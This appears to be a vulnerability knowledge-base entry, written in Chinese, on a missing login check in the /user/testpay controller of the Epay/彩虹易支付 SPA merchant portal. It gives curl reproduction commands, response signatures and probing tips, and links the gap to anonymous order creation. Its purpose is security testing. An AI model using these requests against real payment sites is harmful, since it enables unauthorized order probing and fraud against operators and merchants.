# Epay/秋风支付 SPA 商户端：/user/testpay 控制器级登录门未覆盖

## 0. 一句话

同站 `/user/<module>/<action>` 统一由控制器级鉴权中间件回 `HTTP 200 / 35B {"code":401,"msg":"login required"}`，
但 `/user/testpay` 这个控制器整体没被覆盖：`submit` 直达 CSRF 校验层、`success` 直达订单业务查询层，
后者构成零鉴权订单存在性 oracle，前者只差一枚 `csrf_token`（而该 token 由同样零鉴权的 `init` 免费下发）。

## 1. 前置条件

- 目标为 Epay / 彩虹易支付系 **Vue3 SPA 商户端**：`GET /user/` 返回 `<div id="app">` + `/static/assets/index-<hash>.js`。
- **零账号 / 零 Cookie / 零口令 / 零签名**，只需目标可达。
- 通道铁律：`curl -sk --noproxy '*'` 直连。走平台 mitm 代理对本族常见 TLS EOF / CONNECT 502 / 响应体被改写 → 全阴性假结论。
- 桌面 Chrome UA；串行间隔 ≥3s（本族有站点级限流，批探测要留间隔）。
- `X-Requested-With: XMLHttpRequest` / `Referer: https://<host>/user/` / `Origin: https://<host>` 可任意伪造，**不构成任何门槛**（只影响会不会落到 HTML 兜底页）。
- 本族失败恒为 `HTTP 200 + {"code":4xx}`，**不要拿 HTTP 状态码判成败**。

## 2. 复现（4 发闭环）

### 2.1 主判据 A · `/user/testpay/submit` 已越过登录门

```bash
H='https://<epay-spa-host>'
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
C=(-sk --noproxy '*' -m 25 -A "$UA" \
   -H 'X-Requested-With: XMLHttpRequest' \
   -H "Referer: $H/user/" -H "Origin: $H")

curl "${C[@]}" -X POST -H 'Content-Type: application/json' --data '{}' \
  "$H/user/testpay/submit" -w '\n[%{http_code} %{size_download}B]\n'
```

响应（200 / 37B）：

```json
{"code":400,"msg":"CSRF TOKEN ERROR"}
```

同时下发匿名会话 cookie：

```
Set-Cookie: PHPSESSID=<32hex>; Max-Age=1440; path=/
```

**判据**：body 是 CSRF 业务错误（说明已经进入 action 内的 CSRF 校验），而不是 `login required`。
「发了会话 cookie」本身不是命中，401 路由同样会发 —— 反而说明**会话已建立但未参与登录判定**。

### 2.2 主判据 B · `/user/testpay/success` 零鉴权订单存在性 oracle

```bash
curl "${C[@]}" "$H/user/testpay/success?trade_no=202611120000000001" \
  -w '\n[%{http_code} %{size_download}B]\n'
```

响应（200 / 39B）：

```json
{"code":400,"msg":"订单号不存在"}
```

**判据**：直达订单业务查询层（真按 `trade_no` 查库后回业务错误），不是登录门。
两态可分的语义即「单号存在 / 不存在」；存在时的回显分支本环境未取到（本条目只坐实 oracle，不外推到金额读取）。

### 2.3 阴性对照（缺一不可，否则会把单点错配写成全站裸奔）

```bash
# ① 同前缀业务路由必须仍被登录门拦住
curl "${C[@]}" -X POST -H 'Content-Type: application/json' --data '{}' "$H/user/order/list"
#   → 200 / 35B  {"code":401,"msg":"login required"}

# ② 不存在的动作必须落到应用层 404（与 401 同为 35B，只看长度必然误判）
curl "${C[@]}" "$H/user/account/nosuchroute"
#   → 200 / 35B  {"code":404,"msg":"page not found"}

# ③ 覆盖面确认：抽样 27 条 /user/<module>/<action>
#    uploadFile / uploadImage / applyments / testpay / getContractUrl / printOrder / channelList /
#    getFormData / checkBankCard / getBankList / apiinfo / getTotpStatus / settle / list /
#    profitsharing / orderList / order / statistics / mySubchannelList ...
#   → 除 testpay 家族外全部 200 / 35B {"code":401,"msg":"login required"}
```

## 3. 判据矩阵（本族速查）

| 观测 | 含义 |
|---|---|
| 200 / 35B `{"code":401,"msg":"login required"}` | 命中控制器级登录门 |
| 200 / 35B `{"code":404,"msg":"page not found"}` | 动作/路由不存在（**与上一行等长，必须读 body**） |
| 200 / 37B `{"code":400,"msg":"CSRF TOKEN ERROR"}` | **已越过登录门**，卡在 action 内 CSRF 校验 |
| 200 / 39B `{"code":400,"msg":"订单号不存在"}` | **已越过登录门**，直达订单查询层 |
| 200 / 2000B+ HTML | 落到自定义兜底页（多半缺 X-Requested-With / 打错架构），结论作废 |

## 4. 影响

1. **`success` 是零鉴权订单存在性 oracle**：无需任何凭据即可用 `trade_no` 判定订单是否存在于本平台订单库（点值抽样用，禁止区间枚举）。
2. **`submit` 的实际效果等价匿名建单**：本控制器只校验 `csrf_token`，而该 token 由同样零鉴权的 `GET /user/testpay/init` 直接下发（同目标 kb#28505 已实测：`init` 拿 32hex token + `captcha_open=0`，随后 `submit` 回 200/96B 并返回真实 19 位单号）。⇒ 「控制器级登录门未覆盖」不是理论缺口，是匿名建单链的第一环。
3. **不直接泄露用户/资金数据**：`success` 的 400 分支只回「订单号不存在」，未验证命中分支的字段回显；`submit` 落点是平台固定测试商户（`$conf['test_pay_uid']`）。故定 **medium**，不虚报 high。

## 5. 常见失败原因

1. **走了代理**：TLS EOF / 502 / body 被改写 → 全部读成阴性。必须 `--noproxy '*'`。
2. **拿长度当判据**：401 与 404 都是 35B，只有 body 文本能区分；反过来，37B/39B 才能证明越过了登录门。
3. **csrf 复用**：`csrf_token` 与会话/时效绑定 —— task#216 记录的旧 token 在本轮重放同样回 `CSRF TOKEN ERROR`。必须同一 cookie jar 内先 `GET /user/testpay/init` 现取。
4. **打错架构**：老模板（`/user/login.php`）与 SPA 变体路径完全不同；`/user/ajax.php?act=testpay` 在 SPA 分支回 404，别据此判「目标很严」。
5. **只测一个 action 就下结论**：覆盖缺口是**控制器级**的，必须同时给出「同控制器命中 + 同前缀其它控制器 401」两侧证据。
6. **不带 X-Requested-With**：可能落到 2020B 级自定义 HTML 404 页，把存在性判断全带偏。

## 6. 与既有条目的关系

- **kb#28505**（同目标 task#216）：`/user/testpay/submit` 的 **money 无服务端校验**（0.001 / 999999 均可建单，金额被平台 RSA2 私钥签进支付宝官方表单）。本条补充的是**为什么能零会话走到那一步**——鉴权覆盖缺口本身；两条互为前提，打点顺序建议：本条定性 → kb#28505 取金额结论。
- **kb#28270**（negative，同目标）：纠正「真实落库端点是 `/user/testpay/submit` 而非 `/user/ajax.php?act=testpay`」，且 `/pay/notify/` 验签成立不可零凭据伪造；与本条不冲突。
- **kb#28400**（pay.clygen.com 实例）：同族 SPA 的 `/user/<module>/<action>` 架构与 session 门（`account/userinfo` → 302），是做「阴性对照」的范式来源。
- **kb#28535**（同目标，negative）：ThinkPHP `s=` 分发面的两层 404 判据 —— 本条的 35B `page not found` 就是其中的「应用层 JSON 拒绝」层，同长不同义，可直接复用其结论。